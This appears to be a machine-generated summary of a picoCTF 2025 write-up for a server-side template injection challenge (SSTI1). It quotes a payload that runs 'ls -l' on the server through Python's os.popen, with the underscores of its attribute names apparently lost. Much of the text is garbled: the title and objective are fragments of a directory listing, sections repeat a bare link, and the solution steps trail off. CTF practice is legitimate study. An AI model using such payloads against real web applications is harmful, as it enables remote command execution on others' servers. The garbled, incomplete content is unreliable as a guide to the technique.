# total 12 drwxr-xr-x 2 root root 32 Apr 12 10:09 pycache -rwxr-xr-x 1 root root 1241 Mar 6 03:27 app.py -rw-r--r-- 1 root root 58 Mar 6 19:44 flag -rwxr-xr-x 1 root root 268 Mar

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E9D6DAE689B43946`
> Repository: Cajac/picoCTF-Writeups
> Original path: picoCTF_2025/Web_Exploitation/SSTI1.md
> Source: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2025/Web_Exploitation/SSTI1.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** picoCTF
**Difficulty:** easy

## Description

Challenge link: https://learn.cylabacademy.org/library/492

## Concept

Challenge link: https://learn.cylabacademy.org/library/492

## Objective

Reproduce the documented solution for total 12 drwxr-xr-x 2 root root 32 Apr 12 10:09 pycache -rwxr-xr-x 1 root root 1241 Mar 6 03:27 app.py -rw-r--r-- 1 root root 58 Mar 6 19:44 flag -rwxr-xr-x 1 root root 268 Mar and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge information
- Solution
- Look for the flag

## Phases

### analysis: Challenge information

Challenge link: https://learn.cylabacademy.org/library/492

**Expected:** Level: Easy
Points: 100
Tags: Web Exploitation, picoCTF 2025, browser_webshell_solvable
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Author: VENAX

Description:
I made a cool website where you can announce whatever you want! 
Try it out!
I heard templating is a cool and modular way to build web apps! 
Check out my website here!

Hints:
1. Server Side Template Injection

### exploitation: Solution

Browse to the web site and you will see a web page that includes the text followed by an input text box and an OK-button.

**Expected:** Home
I built a cool website that lets you announce whatever you want!*

What do you want to announce:

### flag_recovery: Look for the flag

Using the payload {{request.application.globals.builtins.import('os').popen('ls -l').read()}} we get the following result So now we have the name and location of the flag

Documented artifact:
html

## Source

- Repository: `Cajac/picoCTF-Writeups`
- Path: `picoCTF_2025/Web_Exploitation/SSTI1.md`
- Commit: `294db2d7d9e1280a11735a2e0d68c72338fec598`
- URL: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2025/Web_Exploitation/SSTI1.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
